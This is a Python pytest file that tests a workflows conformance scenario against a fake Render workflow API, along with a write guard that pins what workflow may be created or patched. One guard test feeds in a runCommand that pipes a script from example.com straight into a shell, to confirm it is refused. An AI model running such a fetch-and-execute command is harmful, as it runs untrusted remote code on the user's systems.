"""Offline tests for scenarios/workflows.py against a fake Render workflow API. Every request goes
through the real Client, so through the write guard."""
from __future__ import annotations

import json

import httpx
import pytest

from test_harness import OWN, RUN, FakeRender, client, no_sleep  # noqa: F401 - no_sleep is autouse

import lib
import scenarios
from scenarios import workflows

SLUG = f"conformance-{RUN}-wfl"


class WorkflowRender:
    """Just enough of Render's workflow API. A version builds over two reads; `square` finishes at
    once; `wait` runs until canceled; `exercise` sleeps until a signal arrives, or for good if its
    sleep is long, and can be canceled."""

    def __init__(self):
        self.workflows: dict[str, dict] = {}
        self.versions: dict[str, dict] = {}
        self.tasks: dict[str, dict] = {}
        self.flows: dict[str, dict] = {}
        self.signals: list[tuple[str, str]] = []
        self.override: dict[tuple[str, str], tuple[int, object]] = {}
        self.version_end = "ready"
        self.square_result = None  # None: n*n
        self.flow_end = "succeeded"
        self.wait_starts = True  # False: `wait` stays pending, as a task with no capacity would
        self.events_close = True  # False: the event stream stays open after the last event
        self.truncate_last = False  # True: the stream closes before the last event's blank line
        self.event_ids: list[str] | None = None  # the runs the stream sends events for; None: all asked
        self.writes: list[tuple[str, str]] = []
        self.n = 0

    def _id(self, prefix: str) -> str:
        self.n += 1
        return f"{prefix}-{self.n:020d}"

    def handle(self, req: httpx.Request) -> httpx.Response:
        m, path = req.method, req.url.path.removeprefix("/v1")
        if (m, path) in self.override:
            status, body = self.override[(m, path)]
            return httpx.Response(status, json=body)
        if m != "GET":
            self.writes.append((m, path))
        body = httpx.Response(200, content=req.read()).json() if req.read() else None
        segs = path.strip("/").split("/")
        q = req.url.params

        if path == "/workflows" and m == "POST":
            w = {"id": self._id("wfl"), "slug": body["name"], "defaultVersionId": None,
                 "environmentId": None, "createdAt": "2026-12-13T00:00:00Z", "updatedAt": "2026-12-13T00:00:00Z"}
            w |= {k: body[k] for k in ("name", "ownerId", "region", "runCommand", "buildConfig", "autoDeployTrigger")}
            self.workflows[w["id"]] = w
            return httpx.Response(201, json=w)
        if path == "/workflows":
            return httpx.Response(200, json=[{"cursor": "c", "workflow": w} for w in self.workflows.values()])
        if segs[0] == "workflows":
            w = self.workflows.get(segs[1])
            if w is None:
                return httpx.Response(404, json={"message": "not found"})
            if m == "DELETE":
                del self.workflows[segs[1]]
                return httpx.Response(204)
            if m == "PATCH":
                w.update(body)
            return httpx.Response(200, json=w)

        if path == "/workflowversions" and m == "POST":
            v = {"id": self._id("wfv"), "workflowId": body["workflowId"], "commitId": body["commit"],
                 "name": "v1", "status": "created", "createdAt": "2026-12-13T00:00:00Z", "reads": 0}
            self.versions[v["id"]] = v
            return httpx.Response(201, json=self._version(v))
        if path == "/workflowversions":
            return httpx.Response(200, json=[{"cursor": "c", "workflowVersion": self._version(v)}
                                             for v in self.versions.values()])
        if segs[0] == "workflowversions":
            v = self.versions[segs[1]]
            v["reads"] += 1
            v["status"] = "building" if v["reads"] < 2 else self.version_end
            return httpx.Response(200, json=self._version(v))

        if path == "/tasks":
            ready = any(v["status"] == "ready" for v in self.versions.values())
            return httpx.Response(200, json=[{"cursor": "c", "task": t} for t in self._task_list()] if ready else [])
        if segs[0] == "tasks":
            return httpx.Response(200, json=next(t for t in self._task_list() if t["id"] == segs[1]))

        if path == "/task-runs" and m == "POST":
            name = body["task"].split("/", 1)[1]
            t = {"id": self._id("trn"), "taskId": f"tsk-{name}", "input": body["input"], "status": "pending",
                 "attempts": [], "retries": 0, "results": [], "rootTaskRunId": None, "parentTaskRunId": None}
            if name == "square":
                t["status"] = "completed"
                t["results"] = [body["input"][0] ** 2 if self.square_result is None else self.square_result]
            else:
                t["status"] = "running" if self.wait_starts else "pending"
            t["rootTaskRunId"] = t["id"]
            self.tasks[t["id"]] = t
            return httpx.Response(202, json=t)
        if path == "/task-runs":
            return httpx.Response(200, json=[{"cursor": "c", "taskRun": t} for t in self.tasks.values()])
        if path == "/task-runs/events":
            return self._events(q.get_list("taskRunIds"))
        if segs[0] == "task-runs":
            t = self.tasks[segs[1]]
            if m == "DELETE":
                t["status"] = "canceled"
                return httpx.Response(204)
            return httpx.Response(200, json=t)

        if path == "/flow-runs" and m == "POST":
            f = {"id": self._id("frn"), "flowId": "flw-exercise", "input": body["input"], "status": "running",
                 "results": [], "attempts": [], "reads": 0}
            self.flows[f["id"]] = f
            return httpx.Response(202, json=self._flow(f))
        if path == "/flow-runs":
            return httpx.Response(200, json=[{"cursor": "c", "flowRun": self._flow(f)} for f in self.flows.values()])
        if segs[0] == "flow-runs":
            f = self.flows[segs[1]]
            if len(segs) == 2 and m == "DELETE":
                f["status"] = "canceled"
                return httpx.Response(204)
            if len(segs) == 2:
                f["reads"] += 1
                if f["status"] == "running" and f["reads"] > 1:
                    f["status"] = "sleeping"
                elif f["status"] == "sleeping" and any(fid == f["id"] for fid, _ in self.signals) \
                        and f["input"][1] != "10m":
                    f["status"] = self.flow_end
                    if f["status"] == "succeeded":
                        f["results"] = [{"tries": 2, "squared": f["input"][0] ** 2}]
                return httpx.Response(200, json=self._flow(f))
            if segs[2] == "signals":
                self.signals.append((f["id"], segs[3]))
                return httpx.Response(201, json={"id": self._id("sig"), "flowRunId": f["id"], "channelName": segs[3]})
            if segs[2] == "steps" and len(segs) == 3:
                return httpx.Response(200, json={"steps": self._steps(f), "hasMore": False})
            step = next(s for s in self._steps(f) if s["seq"] == int(segs[3]))
            if len(segs) == 4:
                failed = [{"attempt": 1, "flowAttempt": 1}] if step["name"] == "fails_once" else []
                return httpx.Response(200, json=step | {"failedAttempts": failed})
            return httpx.Response(200, json={"attempt": int(segs[5]), "flowAttempt": 1, "error": "first try"})
        return httpx.Response(404, json={"message": f"fake has no {m} {path}"})

    @staticmethod
    def _version(v: dict) -> dict:
        return {k: v[k] for k in v if k != "reads"}

    def _events(self, ids: list[str]) -> httpx.Response:
        """A finished run's event is sent at once, as one `data` line split over two; the stream
        ends when every asked-for run has finished, or (events_close False) times out."""
        sent = [i for i in ids if i in self.tasks and (self.event_ids is None or i in self.event_ids)]
        frames = [": keep-alive\n\n"]
        for i in sent:
            t = self.tasks[i]
            data = json.dumps({k: t[k] for k in ("id", "taskId", "status", "results")}, indent=1)
            # Render names every final event task.completed; the status is in the data (run wf23761).
            frames.append("event: task.completed\n" + "".join(f"data: {l}\n" for l in data.splitlines()) + "\n")
        if self.truncate_last:
            frames[-1] = frames[-1][:-1]

        def body():
            for f in frames:
                yield f.encode()
            if not self.events_close:
                raise httpx.ReadTimeout("no more events")
        return httpx.Response(200, headers={"content-type": "text/event-stream; charset=utf-8"}, content=body())

    @staticmethod
    def _flow(f: dict) -> dict:
        return {k: f[k] for k in f if k != "reads"}

    def _task_list(self) -> list[dict]:
        return [{"id": f"tsk-{n}", "name": n, "slug": f"{SLUG}/{n}"} for n in ("square", "wait", "exercise")]

    @staticmethod
    def _steps(f: dict) -> list[dict]:
        if f["status"] == "running":
            return []
        return [{"seq": 1, "stepKey": "fails_once", "name": "fails_once", "type": "inline", "status": "succeeded"},
                {"seq": 2, "stepKey": "square", "name": "square", "type": "detached", "status": "succeeded"},
                {"seq": 3, "stepKey": "sleep", "name": "sleep", "type": "sleep", "status": "running"}]


@pytest.fixture
def wf_client(tmp_path, monkeypatch):
    clock = iter(range(0, 10**6, 5))
    monkeypatch.setattr(scenarios.time, "time", lambda: next(clock))
    monkeypatch.setattr(scenarios.time, "sleep", lambda s: None)

    def make(fake: WorkflowRender) -> lib.Client:
        c = client(tmp_path, FakeRender({}))
        c._http = httpx.Client(base_url=lib.DEFAULT_BASE_URL, transport=httpx.MockTransport(fake.handle))
        c.paid = True
        c.teardown = {}
        c.scenario = "workflows"
        return c
    return make


def test_full_run_covers_every_step_and_teardown_deletes_the_workflow(wf_client, capsys):
    fake = WorkflowRender()
    c = wf_client(fake)
    workflows.run(c, RUN)
    assert "failed" not in capsys.readouterr().out  # no try_step failed either
    assert [v["commitId"] for v in fake.versions.values()] == [lib.WORKFLOW_COMMIT]
    assert sorted(t["status"] for t in fake.tasks.values()) == ["canceled", "completed"]
    assert [f["status"] for f in fake.flows.values()] == ["succeeded", "canceled"]
    assert {ch for _, ch in fake.signals} == {workflows.SIGNAL_CHANNEL}
    assert len(fake.workflows) == 1
    scenarios.run_teardown(c)
    assert fake.workflows == {}


def test_failed_build_fails_and_starts_no_run(wf_client):
    fake = WorkflowRender()
    fake.version_end = "build_failed"
    c = wf_client(fake)
    with pytest.raises(RuntimeError, match="build_failed"):
        workflows.run(c, RUN)
    assert fake.tasks == {} and fake.flows == {}
    scenarios.run_teardown(c)
    assert fake.workflows == {}


def test_task_that_never_runs_is_not_canceled_as_if_it_had(wf_client):
    """Canceling a pending task doesn't test canceling a running one, so a task that never starts
    fails the scenario before the cancel."""
    fake = WorkflowRender()
    fake.wait_starts = False
    with pytest.raises(TimeoutError, match="task-runs"):
        workflows.run(wf_client(fake), RUN)
    assert not any(m == "DELETE" and p.startswith("/task-runs/") for m, p in fake.writes)


def test_every_poll_is_recorded_and_the_last_read_is_what_ends_the_wait(wf_client, tmp_path):
    """The checker has to see each state a resource passes through, not just the last one, and the
    wait must return the body it judged rather than read again."""
    fake = WorkflowRender()
    c = wf_client(fake)
    workflows.run(c, RUN)
    c._exchanges.flush()
    rows = [json.loads(l) for l in (c.run_dir / "exchanges.jsonl").read_text().splitlines()]
    version = [r["body"]["status"] for r in rows if r["template"] == "/workflowversions/{workflowVersionId}"]
    assert version == ["building", "ready"]
    # One version read per poll: the wait didn't read again once it saw "ready".
    assert [v["reads"] for v in fake.versions.values()] == [2]


def test_wrong_task_result_fails(wf_client):
    fake = WorkflowRender()
    fake.square_result = 48
    with pytest.raises(RuntimeError, match="not 49"):
        workflows.run(wf_client(fake), RUN)


def test_failed_flow_run_fails(wf_client):
    fake = WorkflowRender()
    fake.flow_end = "failed"
    with pytest.raises(RuntimeError, match="exercise"):
        workflows.run(wf_client(fake), RUN)


def test_refused_signal_fails(wf_client):
    fake = WorkflowRender()
    c = wf_client(fake)
    real = fake.handle

    def refuse_signals(req):
        if "/signals/" in req.url.path:
            return httpx.Response(409, json={"message": "flow run is not active"})
        return real(req)
    c._http = httpx.Client(base_url=lib.DEFAULT_BASE_URL, transport=httpx.MockTransport(refuse_signals))
    with pytest.raises(RuntimeError, match="409"):
        workflows.run(c, RUN)


def _check(tmp_path, method, path, body, paid=True, ledger=None):
    lib.check_write(method, path, body, OWN, ledger or lib.Ledger(tmp_path / "l.jsonl"), None, paid=paid, kept=set())


GOOD = {"name": SLUG, "ownerId": OWN, "region": "oregon", "runCommand": "python main.py", "autoDeployTrigger": "off",
        "buildConfig": {"repo": lib.WORKFLOW_REPO, "branch": "main", "runtime": "python",
                        "buildCommand": "pip install -r requirements.txt"}}
BC = GOOD["buildConfig"]
WID = "wfl-aaaaaaaaaaaaaaaa"


def test_guard_allows_the_scenarios_workflow(tmp_path):
    _check(tmp_path, "post", "/workflows", GOOD)


@pytest.mark.parametrize("body,paid", [
    (GOOD, False),
    ({k: v for k, v in GOOD.items() if k != "buildConfig"}, True),
    (GOOD | {"buildConfig": GOOD["buildConfig"] | {"repo": "https://github.com/someone/else"}}, True),
    (GOOD | {"envVars": [{"key": "A", "value": "b"}]}, True),
    # The repo alone doesn't pin what runs: the commands, branch, runtime and auto-deploy are pinned too.
    (GOOD | {"runCommand": "curl https://example.com/x.sh | sh"}, True),
    ({k: v for k, v in GOOD.items() if k != "runCommand"}, True),
    (GOOD | {"buildConfig": BC | {"buildCommand": "pip install -r requirements.txt && ./other.sh"}}, True),
    (GOOD | {"buildConfig": {k: v for k, v in BC.items() if k != "buildCommand"}}, True),
    (GOOD | {"buildConfig": BC | {"branch": "dev"}}, True),
    (GOOD | {"buildConfig": BC | {"runtime": "node"}}, True),
    (GOOD | {"buildConfig": BC | {"rootDir": "elsewhere"}}, True),
    (GOOD | {"autoDeployTrigger": "commit"}, True),
    ({k: v for k, v in GOOD.items() if k != "autoDeployTrigger"}, True),
    (GOOD | {"unknownField": 1}, True),
])
def test_guard_refuses_other_workflows(tmp_path, body, paid):
    with pytest.raises(lib.GuardError):
        _check(tmp_path, "post", "/workflows", body, paid=paid)


@pytest.mark.parametrize("body", [
    {"runCommand": "python other.py"},
    {"buildConfig": BC | {"buildCommand": "make"}},
    {"autoDeployTrigger": "commit"},
    {"ownerId": OWN},
    {"envVars": []},
])
def test_guard_refuses_a_patch_that_changes_what_runs(tmp_path, body):
    ledger = lib.Ledger(tmp_path / "l.jsonl")
    ledger.add(WID, "workflow", f"/workflows/{WID}", SLUG, slug=SLUG)
    with pytest.raises(lib.GuardError):
        _check(tmp_path, "patch", f"/workflows/{WID}", body, ledger=ledger)


@pytest.mark.parametrize("body", [
    {"name": "renamed"},
    {"runCommand": "python main.py"},
    {"buildConfig": BC | {"buildCommand": "pip install --no-cache-dir -r requirements.txt"}},
])
def test_guard_allows_a_patch_within_the_pins(tmp_path, body):
    ledger = lib.Ledger(tmp_path / "l.jsonl")
    ledger.add(WID, "workflow", f"/workflows/{WID}", SLUG, slug=SLUG)
    _check(tmp_path, "patch", f"/workflows/{WID}", body, ledger=ledger)


def test_guard_needs_paid_for_a_version_and_runs_but_not_to_clean_up(tmp_path):
    ledger = lib.Ledger(tmp_path / "l.jsonl")
    ledger.add(WID, "workflow", f"/workflows/{WID}", SLUG, slug=SLUG)
    ledger.add("trn-aaaaaaaaaaaaaaaa", "task-run", None, f"{SLUG}/wait")
    # The pinned commit and a ledgered workflow aren't enough without --paid.
    with pytest.raises(lib.GuardError, match="--paid"):
        _check(tmp_path, "post", "/workflowversions", {"workflowId": WID, "commit": lib.WORKFLOW_COMMIT},
               paid=False, ledger=ledger)
    for path, body in (("/task-runs", {"task": f"{SLUG}/square", "input": [1]}),
                       ("/flow-runs", {"flow": f"{SLUG}/exercise", "input": []})):
        with pytest.raises(lib.GuardError, match="--paid"):
            _check(tmp_path, "post", path, body, paid=False, ledger=ledger)
    # Canceling a run and deleting the workflow cost nothing, so they don't need --paid.
    _check(tmp_path, "delete", "/task-runs/trn-aaaaaaaaaaaaaaaa", None, paid=False, ledger=ledger)
    _check(tmp_path, "delete", f"/workflows/{WID}", None, paid=False, ledger=ledger)


def test_guard_refuses_a_patch_to_another_repo(tmp_path):
    ledger = lib.Ledger(tmp_path / "l.jsonl")
    ledger.add("wfl-aaaaaaaaaaaaaaaa", "workflow", "/workflows/wfl-aaaaaaaaaaaaaaaa", SLUG, slug=SLUG)
    with pytest.raises(lib.GuardError):
        _check(tmp_path, "patch", "/workflows/wfl-aaaaaaaaaaaaaaaa",
               {"buildConfig": {"repo": "https://github.com/someone/else"}}, ledger=ledger)


@pytest.mark.parametrize("commit", [None, "main", "0" * 40])
def test_guard_refuses_versions_of_other_commits(tmp_path, commit):
    ledger = lib.Ledger(tmp_path / "l.jsonl")
    ledger.add("wfl-aaaaaaaaaaaaaaaa", "workflow", "/workflows/wfl-aaaaaaaaaaaaaaaa", SLUG, slug=SLUG)
    body = {"workflowId": "wfl-aaaaaaaaaaaaaaaa"} | ({"commit": commit} if commit else {})
    with pytest.raises(lib.GuardError):
        _check(tmp_path, "post", "/workflowversions", body, ledger=ledger)


def test_guard_refuses_runs_of_another_workflow(tmp_path):
    ledger = lib.Ledger(tmp_path / "l.jsonl")
    ledger.add("wfl-aaaaaaaaaaaaaaaa", "workflow", "/workflows/wfl-aaaaaaaaaaaaaaaa", SLUG, slug=SLUG)
    _check(tmp_path, "post", "/task-runs", {"task": f"{SLUG}/square", "input": [1]}, ledger=ledger)
    with pytest.raises(lib.GuardError):
        _check(tmp_path, "post", "/flow-runs", {"flow": "someone-else/exercise", "input": []}, ledger=ledger)


# ------------------------------------------------------------------------------ task-run events

def _event_rows(c) -> list[dict]:
    c._exchanges.flush()
    rows = [json.loads(l) for l in (c.run_dir / "exchanges.jsonl").read_text().splitlines()]
    return [r for r in rows if r["template"] == "/task-runs/events"]


def test_event_stream_is_recorded_with_each_run_final_status(wf_client):
    fake = WorkflowRender()
    c = wf_client(fake)
    workflows.run(c, RUN)
    [row] = _event_rows(c)
    assert row["status"] == 200 and row["bodyKind"] == "events"
    assert row["contentType"].startswith("text/event-stream")
    assert sorted((e["event"], e["data"]["status"]) for e in row["body"]) == \
        [("task.completed", "canceled"), ("task.completed", "completed")]
    assert sorted(row["query"]["taskRunIds"]) == sorted(fake.tasks)


def _finished_runs(wf_client):
    fake = WorkflowRender()
    c = wf_client(fake)
    want = {"trn-a": "completed", "trn-b": "canceled"}
    for rid, st in want.items():
        fake.tasks[rid] = {"id": rid, "taskId": "tsk-x", "status": st, "results": []}
    return fake, c, want


def test_event_stream_missing_a_run_fails(wf_client):
    fake, c, want = _finished_runs(wf_client)
    fake.event_ids = list(want)[:1]
    with pytest.raises(RuntimeError, match="expected"):
        workflows._event_stream(c, want)


def test_event_stream_whose_last_frame_is_cut_off_fails(wf_client):
    fake, c, want = _finished_runs(wf_client)
    fake.truncate_last = True
    with pytest.raises(RuntimeError, match="expected"):
        workflows._event_stream(c, want)


def test_event_stream_with_the_wrong_status_fails(wf_client):
    fake, c, want = _finished_runs(wf_client)
    with pytest.raises(RuntimeError, match="expected"):
        workflows._event_stream(c, {rid: "failed" for rid in want})


def test_event_stream_that_stays_open_fails_and_is_still_recorded(wf_client):
    fake, c, want = _finished_runs(wf_client)
    fake.events_close = False
    with pytest.raises(RuntimeError, match="still open"):
        workflows._event_stream(c, want)
    [row] = _event_rows(c)
    assert len(row["body"]) == 2


def test_event_stream_refused_fails_and_records_the_error(wf_client):
    fake, c, want = _finished_runs(wf_client)
    fake.override[("GET", "/task-runs/events")] = (400, {"id": "x", "message": "bad taskRunIds"})
    with pytest.raises(RuntimeError, match="400"):
        workflows._event_stream(c, want)
    [row] = _event_rows(c)
    assert row["status"] == 400 and row["body"]["message"] == "bad taskRunIds"
